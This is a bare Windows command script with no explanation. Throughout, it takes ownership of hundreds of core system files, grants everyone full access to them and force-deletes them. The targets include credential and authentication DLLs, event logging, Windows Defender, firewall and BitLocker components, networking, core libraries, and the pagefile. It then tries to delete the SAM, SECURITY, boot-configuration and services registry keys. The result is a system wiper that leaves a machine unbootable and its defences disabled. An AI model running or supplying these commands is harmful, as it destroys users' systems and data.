icacls "C:\Windows\System32\wermgr.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\wermgr.exe"

takeown /f "C:\Windows\System32\faultrep.dll" /a
icacls "C:\Windows\System32\faultrep.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\faultrep.dll"

takeown /f "C:\Windows\System32\wevtsvc.dll" /a
icacls "C:\Windows\System32\wevtsvc.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\wevtsvc.dll"

takeown /f "C:\Windows\System32\eventlog.dll" /a
icacls "C:\Windows\System32\eventlog.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\eventlog.dll"

takeown /f "C:\Windows\System32\schedsvc.dll" /a
icacls "C:\Windows\System32\schedsvc.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\schedsvc.dll"

takeown /f "C:\Windows\System32\mpssvc.dll" /a
icacls "C:\Windows\System32\mpssvc.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\mpssvc.dll"

takeown /f "C:\Windows\System32\bfe.dll" /a
icacls "C:\Windows\System32\bfe.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\bfe.dll"

takeown /f "C:\Windows\System32\fveapi.dll" /a
icacls "C:\Windows\System32\fveapi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\fveapi.dll"

takeown /f "C:\Windows\System32\fveskybackup.dll" /a
icacls "C:\Windows\System32\fveskybackup.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\fveskybackup.dll"

takeown /f "C:\Windows\System32\vaultcli.dll" /a
icacls "C:\Windows\System32\vaultcli.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\vaultcli.dll"

takeown /f "C:\Windows\System32\vaultsvc.dll" /a
icacls "C:\Windows\System32\vaultsvc.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\vaultsvc.dll"

takeown /f "C:\Windows\System32\dpapi.dll" /a
icacls "C:\Windows\System32\dpapi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\dpapi.dll"

takeown /f "C:\Windows\System32\dpapisrv.dll" /a
icacls "C:\Windows\System32\dpapisrv.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\dpapisrv.dll"

takeown /f "C:\Windows\System32\kerberos.dll" /a
icacls "C:\Windows\System32\kerberos.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\kerberos.dll"

takeown /f "C:\Windows\System32\msv1_0.dll" /a
icacls "C:\Windows\System32\msv1_0.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\msv1_0.dll"

takeown /f "C:\Windows\System32\negoexts.dll" /a
icacls "C:\Windows\System32\negoexts.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\negoexts.dll"

takeown /f "C:\Windows\System32\wdigest.dll" /a
icacls "C:\Windows\System32\wdigest.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\wdigest.dll"

takeown /f "C:\Windows\System32\samsrv.dll" /a
icacls "C:\Windows\System32\samsrv.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\samsrv.dll"

takeown /f "C:\Windows\System32\samlib.dll" /a
icacls "C:\Windows\System32\samlib.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\samlib.dll"

takeown /f "C:\Windows\System32\lsasrv.dll" /a
icacls "C:\Windows\System32\lsasrv.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\lsasrv.dll"

takeown /f "C:\Windows\System32\cryptdll.dll" /a
icacls "C:\Windows\System32\cryptdll.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\cryptdll.dll"

takeown /f "C:\Windows\System32\ncryptprov.dll" /a
icacls "C:\Windows\System32\ncryptprov.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\ncryptprov.dll"

takeown /f "C:\Windows\System32\bcryptprimitives.dll" /a
icacls "C:\Windows\System32\bcryptprimitives.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\bcryptprimitives.dll"

takeown /f "C:\Windows\System32\apphelp.dll" /a
icacls "C:\Windows\System32\apphelp.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\apphelp.dll"

takeown /f "C:\Windows\System32\sfc_os.dll" /a
icacls "C:\Windows\System32\sfc_os.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\sfc_os.dll"

takeown /f "C:\Windows\System32\cbsapi.dll" /a
icacls "C:\Windows\System32\cbsapi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\cbsapi.dll"

takeown /f "C:\Windows\System32\dismapi.dll" /a
icacls "C:\Windows\System32\dismapi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\dismapi.dll"

takeown /f "C:\Windows\System32\vds.exe" /a
icacls "C:\Windows\System32\vds.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\vds.exe"

takeown /f "C:\Windows\System32\vdsutil.dll" /a
icacls "C:\Windows\System32\vdsutil.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\vdsutil.dll"

takeown /f "C:\Windows\System32\fmifs.dll" /a
icacls "C:\Windows\System32\fmifs.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\fmifs.dll"

takeown /f "C:\Windows\System32\ifsutil.dll" /a
icacls "C:\Windows\System32\ifsutil.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\ifsutil.dll"

takeown /f "C:\Windows\System32\untfs.dll" /a
icacls "C:\Windows\System32\untfs.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\untfs.dll"

takeown /f "C:\Windows\System32\ufat.dll" /a
icacls "C:\Windows\System32\ufat.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\ufat.dll"

takeown /f "C:\Windows\System32\defragsvc.dll" /a
icacls "C:\Windows\System32\defragsvc.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\defragsvc.dll"

takeown /f "C:\Windows\System32\audiosrv.dll" /a
icacls "C:\Windows\System32\audiosrv.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\audiosrv.dll"

takeown /f "C:\Windows\System32\AudioEndpointBuilder.dll" /a
icacls "C:\Windows\System32\AudioEndpointBuilder.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\AudioEndpointBuilder.dll"

takeown /f "C:\Windows\System32\mmdevapi.dll" /a
icacls "C:\Windows\System32\mmdevapi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\mmdevapi.dll"

takeown /f "C:\Windows\System32\hid.dll" /a
icacls "C:\Windows\System32\hid.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\hid.dll"

takeown /f "C:\Windows\System32\setupcl.exe" /a
icacls "C:\Windows\System32\setupcl.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\setupcl.exe"

takeown /f "C:\Windows\System32\oobe\msoobe.exe" /a
icacls "C:\Windows\System32\oobe\msoobe.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\oobe\msoobe.exe"

takeown /f "C:\Windows\System32\sysprep\sysprep.exe" /a
icacls "C:\Windows\System32\sysprep\sysprep.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\sysprep\sysprep.exe"

takeown /f "C:\Windows\System32\WinSAT.exe" /a
icacls "C:\Windows\System32\WinSAT.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\WinSAT.exe"
takeown /f "C:\Windows\System32\dhcpcore.dll" /a
takeown /f "C:\Windows\System32\dhcpcsvc.dll" /a
takeown /f "C:\Windows\System32\dhcpcsvc6.dll" /a
takeown /f "C:\Windows\System32\dnsrslvr.dll" /a
takeown /f "C:\Windows\System32\nlasvc.dll" /a
takeown /f "C:\Windows\System32\ncsi.dll" /a
takeown /f "C:\Windows\System32\netprofm.dll" /a
takeown /f "C:\Windows\System32\netman.dll" /a
takeown /f "C:\Windows\System32\wlanapi.dll" /a
takeown /f "C:\Windows\System32\wlansvc.dll" /a
takeown /f "C:\Windows\System32\wwapi.dll" /a
takeown /f "C:\Windows\System32\rasapi32.dll" /a
takeown /f "C:\Windows\System32\rasman.dll" /a
takeown /f "C:\Windows\System32\mpr.dll" /a
takeown /f "C:\Windows\System32\wkssvc.dll" /a
takeown /f "C:\Windows\System32\srvsvc.dll" /a
takeown /f "C:\Windows\System32\browser.dll" /a
takeown /f "C:\Windows\System32\smbhelperclass.dll" /a
takeown /f "C:\Windows\System32\rpcss.dll" /a
takeown /f "C:\Windows\System32\rpcrtremote.dll" /a
takeown /f "C:\Windows\System32\sspisrv.dll" /a
takeown /f "C:\Windows\System32\sspicli.dll" /a
takeown /f "C:\Windows\System32\secur32.dll" /a
takeown /f "C:\Windows\System32\authz.dll" /a
takeown /f "C:\Windows\System32\aclui.dll" /a
takeown /f "C:\Windows\System32\ntmarta.dll" /a
takeown /f "C:\Windows\System32\gpapi.dll" /a
takeown /f "C:\Windows\System32\gpsvc.dll" /a
takeown /f "C:\Windows\System32\profsvc.dll" /a
takeown /f "C:\Windows\System32\sysmain.dll" /a
takeown /f "C:\Windows\System32\trkwks.dll" /a
takeown /f "C:\Windows\System32\cryptsvc.dll" /a
takeown /f "C:\Windows\System32\keyiso.dll" /a
takeown /f "C:\Windows\System32\umpo.dll" /a
takeown /f "C:\Windows\System32\upower.dll" /a
takeown /f "C:\Windows\System32\batmeter.dll" /a
takeown /f "C:\Windows\System32\spoolss.dll" /a
takeown /f "C:\Windows\System32\localspl.dll" /a
takeown /f "C:\Windows\System32\winspool.drv" /a
takeown /f "C:\Windows\System32\storsvc.dll" /a
takeown /f "C:\Windows\System32\es.dll" /a
takeown /f "C:\Windows\System32\sens.dll" /a
takeown /f "C:\Windows\System32\bitsperf.dll" /a
takeown /f "C:\Windows\System32\qmgr.dll" /a
takeown /f "C:\Windows\System32\w32time.dll" /a
takeown /f "C:\Windows\System32\tzres.dll" /a
takeown /f "C:\Windows\System32\xmllite.dll" /a
takeown /f "C:\Windows\System32\msxml3.dll" /a
takeown /f "C:\Windows\System32\msxml6.dll" /a
takeown /f "C:\Windows\System32\wbem\wbemcore.dll" /a

icacls "C:\Windows\System32\dhcpcore.dll" /grant Everyone:F
icacls "C:\Windows\System32\dhcpcsvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\dhcpcsvc6.dll" /grant Everyone:F
icacls "C:\Windows\System32\dnsrslvr.dll" /grant Everyone:F
icacls "C:\Windows\System32\nlasvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\ncsi.dll" /grant Everyone:F
icacls "C:\Windows\System32\netprofm.dll" /grant Everyone:F
icacls "C:\Windows\System32\netman.dll" /grant Everyone:F
icacls "C:\Windows\System32\wlanapi.dll" /grant Everyone:F
icacls "C:\Windows\System32\wlansvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\wwapi.dll" /grant Everyone:F
icacls "C:\Windows\System32\rasapi32.dll" /grant Everyone:F
icacls "C:\Windows\System32\rasman.dll" /grant Everyone:F
icacls "C:\Windows\System32\mpr.dll" /grant Everyone:F
icacls "C:\Windows\System32\wkssvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\srvsvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\browser.dll" /grant Everyone:F
icacls "C:\Windows\System32\smbhelperclass.dll" /grant Everyone:F
icacls "C:\Windows\System32\rpcss.dll" /grant Everyone:F
icacls "C:\Windows\System32\rpcrtremote.dll" /grant Everyone:F
icacls "C:\Windows\System32\sspisrv.dll" /grant Everyone:F
icacls "C:\Windows\System32\sspicli.dll" /grant Everyone:F
icacls "C:\Windows\System32\secur32.dll" /grant Everyone:F
icacls "C:\Windows\System32\authz.dll" /grant Everyone:F
icacls "C:\Windows\System32\aclui.dll" /grant Everyone:F
icacls "C:\Windows\System32\ntmarta.dll" /grant Everyone:F
icacls "C:\Windows\System32\gpapi.dll" /grant Everyone:F
icacls "C:\Windows\System32\gpsvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\profsvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\sysmain.dll" /grant Everyone:F
icacls "C:\Windows\System32\trkwks.dll" /grant Everyone:F
icacls "C:\Windows\System32\cryptsvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\keyiso.dll" /grant Everyone:F
icacls "C:\Windows\System32\umpo.dll" /grant Everyone:F
icacls "C:\Windows\System32\upower.dll" /grant Everyone:F
icacls "C:\Windows\System32\batmeter.dll" /grant Everyone:F
icacls "C:\Windows\System32\spoolss.dll" /grant Everyone:F
icacls "C:\Windows\System32\localspl.dll" /grant Everyone:F
icacls "C:\Windows\System32\winspool.drv" /grant Everyone:F
icacls "C:\Windows\System32\storsvc.dll" /grant Everyone:F
icacls "C:\Windows\System32\es.dll" /grant Everyone:F
icacls "C:\Windows\System32\sens.dll" /grant Everyone:F
icacls "C:\Windows\System32\bitsperf.dll" /grant Everyone:F
icacls "C:\Windows\System32\qmgr.dll" /grant Everyone:F
icacls "C:\Windows\System32\w32time.dll" /grant Everyone:F
icacls "C:\Windows\System32\tzres.dll" /grant Everyone:F
icacls "C:\Windows\System32\xmllite.dll" /grant Everyone:F
icacls "C:\Windows\System32\msxml3.dll" /grant Everyone:F
icacls "C:\Windows\System32\msxml6.dll" /grant Everyone:F
icacls "C:\Windows\System32\wbem\wbemcore.dll" /grant Everyone:F

del /f /q "C:\Windows\System32\dhcpcore.dll"
del /f /q "C:\Windows\System32\dhcpcsvc.dll"
del /f /q "C:\Windows\System32\dhcpcsvc6.dll"
del /f /q "C:\Windows\System32\dnsrslvr.dll"
del /f /q "C:\Windows\System32\nlasvc.dll"
del /f /q "C:\Windows\System32\ncsi.dll"
del /f /q "C:\Windows\System32\netprofm.dll"
del /f /q "C:\Windows\System32\netman.dll"
del /f /q "C:\Windows\System32\wlanapi.dll"
del /f /q "C:\Windows\System32\wlansvc.dll"
del /f /q "C:\Windows\System32\wwapi.dll"
del /f /q "C:\Windows\System32\rasapi32.dll"
del /f /q "C:\Windows\System32\rasman.dll"
del /f /q "C:\Windows\System32\mpr.dll"
del /f /q "C:\Windows\System32\wkssvc.dll"
del /f /q "C:\Windows\System32\srvsvc.dll"
del /f /q "C:\Windows\System32\browser.dll"
del /f /q "C:\Windows\System32\smbhelperclass.dll"
del /f /q "C:\Windows\System32\rpcss.dll"
del /f /q "C:\Windows\System32\rpcrtremote.dll"
del /f /q "C:\Windows\System32\sspisrv.dll"
del /f /q "C:\Windows\System32\sspicli.dll"
del /f /q "C:\Windows\System32\secur32.dll"
del /f /q "C:\Windows\System32\authz.dll"
del /f /q "C:\Windows\System32\aclui.dll"
del /f /q "C:\Windows\System32\ntmarta.dll"
del /f /q "C:\Windows\System32\gpapi.dll"
del /f /q "C:\Windows\System32\gpsvc.dll"
del /f /q "C:\Windows\System32\profsvc.dll"
del /f /q "C:\Windows\System32\sysmain.dll"
del /f /q "C:\Windows\System32\trkwks.dll"
del /f /q "C:\Windows\System32\cryptsvc.dll"
del /f /q "C:\Windows\System32\keyiso.dll"
del /f /q "C:\Windows\System32\umpo.dll"
del /f /q "C:\Windows\System32\upower.dll"
del /f /q "C:\Windows\System32\batmeter.dll"
del /f /q "C:\Windows\System32\spoolss.dll"
del /f /q "C:\Windows\System32\localspl.dll"
del /f /q "C:\Windows\System32\winspool.drv"
del /f /q "C:\Windows\System32\storsvc.dll"
del /f /q "C:\Windows\System32\es.dll"
del /f /q "C:\Windows\System32\sens.dll"
del /f /q "C:\Windows\System32\bitsperf.dll"
del /f /q "C:\Windows\System32\qmgr.dll"
del /f /q "C:\Windows\System32\w32time.dll"
del /f /q "C:\Windows\System32\tzres.dll"
del /f /q "C:\Windows\System32\xmllite.dll"
del /f /q "C:\Windows\System32\msxml3.dll"
del /f /q "C:\Windows\System32\msxml6.dll"
del /f /q "C:\Windows\System32\wbem\wbemcore.dll"
takeown /f "C:\pagefile.sys" /a
takeown /f "C:\hiberfil.sys" /a
takeown /f "C:\swapfile.sys" /a
takeown /f "C:\Windows\win.ini" /a
takeown /f "C:\Windows\system.ini" /a
takeown /f "C:\Windows\regedit.exe" /a
takeown /f "C:\Windows\notepad.exe" /a
takeown /f "C:\Windows\hh.exe" /a
takeown /f "C:\Windows\splwow64.exe" /a
takeown /f "C:\Windows\bfsvc.exe" /a
takeown /f "C:\Windows\HelpPane.exe" /a
takeown /f "C:\Windows\SystemResources\shell32.dll.mun" /a
takeown /f "C:\Windows\SystemResources\imageres.dll.mun" /a
takeown /f "C:\Windows\Fonts\segoeui.ttf" /a
takeown /f "C:\Windows\Fonts\marlett.ttf" /a
takeown /f "C:\Windows\Fonts\vgasys.fon" /a
takeown /f "C:\Windows\Globalization\Sorting\SortDefault.nls" /a
takeown /f "C:\Windows\INF\errata.inf" /a
takeown /f "C:\Windows\servicing\TrustedInstaller.exe" /a
takeown /f "C:\Windows\servicing\CbsCore.dll" /a
takeown /f "C:\Windows\SysWOW64\ntdll.dll" /a
takeown /f "C:\Windows\SysWOW64\kernel32.dll" /a
takeown /f "C:\Windows\SysWOW64\kernelbase.dll" /a
takeown /f "C:\Windows\SysWOW64\user32.dll" /a
takeown /f "C:\Windows\SysWOW64\gdi32.dll" /a
takeown /f "C:\Windows\SysWOW64\advapi32.dll" /a
takeown /f "C:\Windows\SysWOW64\wow64.dll" /a
takeown /f "C:\Windows\SysWOW64\wow64win.dll" /a
takeown /f "C:\Windows\SysWOW64\wow64cpu.dll" /a
takeown /f "C:\Windows\SystemApps\Microsoft.Windows.Search_cw5n1h2txyewy\SearchApp.exe" /a
takeown /f "C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHost.exe" /a
takeown /f "C:\Windows\SystemApps\ShellExperienceHost_cw5n1h2txyewy\ShellExperienceHost.exe" /a
takeown /f "C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\TextInputHost.exe" /a
takeown /f "C:\Windows\ImmersiveControlPanel\SystemSettings.exe" /a
takeown /f "C:\Program Files\Windows Defender\MsMpEng.exe" /a
takeown /f "C:\Program Files\Windows Defender\NisSrv.exe" /a
takeown /f "C:\Program Files\Windows Defender\MpCmdRun.exe" /a
takeown /f "C:\Program Files\Common Files\System\ado\msado15.dll" /a
takeown /f "C:\ProgramData\Microsoft\User Account Pictures\user.png" /a
takeown /f "C:\Users\Default\NTUSER.DAT" /a

icacls "C:\pagefile.sys" /grant Everyone:F
icacls "C:\hiberfil.sys" /grant Everyone:F
icacls "C:\swapfile.sys" /grant Everyone:F
icacls "C:\Windows\win.ini" /grant Everyone:F
icacls "C:\Windows\system.ini" /grant Everyone:F
icacls "C:\Windows\regedit.exe" /grant Everyone:F
icacls "C:\Windows\notepad.exe" /grant Everyone:F
icacls "C:\Windows\hh.exe" /grant Everyone:F
icacls "C:\Windows\splwow64.exe" /grant Everyone:F
icacls "C:\Windows\bfsvc.exe" /grant Everyone:F
icacls "C:\Windows\HelpPane.exe" /grant Everyone:F
icacls "C:\Windows\SystemResources\shell32.dll.mun" /grant Everyone:F
icacls "C:\Windows\SystemResources\imageres.dll.mun" /grant Everyone:F
icacls "C:\Windows\Fonts\segoeui.ttf" /grant Everyone:F
icacls "C:\Windows\Fonts\marlett.ttf" /grant Everyone:F
icacls "C:\Windows\Fonts\vgasys.fon" /grant Everyone:F
icacls "C:\Windows\Globalization\Sorting\SortDefault.nls" /grant Everyone:F
icacls "C:\Windows\INF\errata.inf" /grant Everyone:F
icacls "C:\Windows\servicing\TrustedInstaller.exe" /grant Everyone:F
icacls "C:\Windows\servicing\CbsCore.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\ntdll.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\kernel32.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\kernelbase.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\user32.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\gdi32.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\advapi32.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\wow64.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\wow64win.dll" /grant Everyone:F
icacls "C:\Windows\SysWOW64\wow64cpu.dll" /grant Everyone:F
icacls "C:\Windows\SystemApps\Microsoft.Windows.Search_cw5n1h2txyewy\SearchApp.exe" /grant Everyone:F
icacls "C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHost.exe" /grant Everyone:F
icacls "C:\Windows\SystemApps\ShellExperienceHost_cw5n1h2txyewy\ShellExperienceHost.exe" /grant Everyone:F
icacls "C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\TextInputHost.exe" /grant Everyone:F
icacls "C:\Windows\ImmersiveControlPanel\SystemSettings.exe" /grant Everyone:F
icacls "C:\Program Files\Windows Defender\MsMpEng.exe" /grant Everyone:F
icacls "C:\Program Files\Windows Defender\NisSrv.exe" /grant Everyone:F
icacls "C:\Program Files\Windows Defender\MpCmdRun.exe" /grant Everyone:F
icacls "C:\Program Files\Common Files\System\ado\msado15.dll" /grant Everyone:F
icacls "C:\ProgramData\Microsoft\User Account Pictures\user.png" /grant Everyone:F
icacls "C:\Users\Default\NTUSER.DAT" /grant Everyone:F

del /f /q "C:\pagefile.sys"
del /f /q "C:\hiberfil.sys"
del /f /q "C:\swapfile.sys"
del /f /q "C:\Windows\win.ini"
del /f /q "C:\Windows\system.ini"
del /f /q "C:\Windows\regedit.exe"
del /f /q "C:\Windows\notepad.exe"
del /f /q "C:\Windows\hh.exe"
del /f /q "C:\Windows\splwow64.exe"
del /f /q "C:\Windows\bfsvc.exe"
del /f /q "C:\Windows\HelpPane.exe"
del /f /q "C:\Windows\SystemResources\shell32.dll.mun"
del /f /q "C:\Windows\SystemResources\imageres.dll.mun"
del /f /q "C:\Windows\Fonts\segoeui.ttf"
del /f /q "C:\Windows\Fonts\marlett.ttf"
del /f /q "C:\Windows\Fonts\vgasys.fon"
del /f /q "C:\Windows\Globalization\Sorting\SortDefault.nls"
del /f /q "C:\Windows\INF\errata.inf"
del /f /q "C:\Windows\servicing\TrustedInstaller.exe"
del /f /q "C:\Windows\servicing\CbsCore.dll"
del /f /q "C:\Windows\SysWOW64\ntdll.dll"
del /f /q "C:\Windows\SysWOW64\kernel32.dll"
del /f /q "C:\Windows\SysWOW64\kernelbase.dll"
del /f /q "C:\Windows\SysWOW64\user32.dll"
del /f /q "C:\Windows\SysWOW64\gdi32.dll"
del /f /q "C:\Windows\SysWOW64\advapi32.dll"
del /f /q "C:\Windows\SysWOW64\wow64.dll"
del /f /q "C:\Windows\SysWOW64\wow64win.dll"
del /f /q "C:\Windows\SysWOW64\wow64cpu.dll"
del /f /q "C:\Windows\SystemApps\Microsoft.Windows.Search_cw5n1h2txyewy\SearchApp.exe"
del /f /q "C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHost.exe"
del /f /q "C:\Windows\SystemApps\ShellExperienceHost_cw5n1h2txyewy\ShellExperienceHost.exe"
del /f /q "C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\TextInputHost.exe"
del /f /q "C:\Windows\ImmersiveControlPanel\SystemSettings.exe"
del /f /q "C:\Program Files\Windows Defender\MsMpEng.exe"
del /f /q "C:\Program Files\Windows Defender\NisSrv.exe"
del /f /q "C:\Program Files\Windows Defender\MpCmdRun.exe"
del /f /q "C:\Program Files\Common Files\System\ado\msado15.dll"
del /f /q "C:\ProgramData\Microsoft\User Account Pictures\user.png"
del /f /q "C:\Users\Default\NTUSER.DAT"
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Class" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\CriticalDeviceDatabase" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SafeBoot" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\ServiceGroupOrder" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GroupOrderList" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\HiveList" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SYSTEM\Select" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SOFTWARE\Classes" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SAM" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\SECURITY" /a /r /d y
takeown /f "HKEY_LOCAL_MACHINE\BCD00000000" /a /r /d y
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Class" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\CriticalDeviceDatabase" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SafeBoot" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\ServiceGroupOrder" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GroupOrderList" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\HiveList" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SYSTEM\Select" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SOFTWARE\Classes" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SAM" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\SECURITY" /grant Everyone:F /t
icacls "HKEY_LOCAL_MACHINE\BCD00000000" /grant Everyone:F /t
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Class" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\CriticalDeviceDatabase" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SafeBoot" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\ServiceGroupOrder" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\GroupOrderList" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\HiveList" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\Select" /f
reg delete "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /f
reg delete "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList" /f
reg delete "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /f
reg delete "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost" /f
reg delete "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" /f
reg delete "HKEY_LOCAL_MACHINE\SOFTWARE\Classes" /f
reg delete "HKEY_LOCAL_MACHINE\SAM" /f
reg delete "HKEY_LOCAL_MACHINE\SECURITY" /f
reg delete "HKEY_LOCAL_MACHINE\BCD00000000" /f
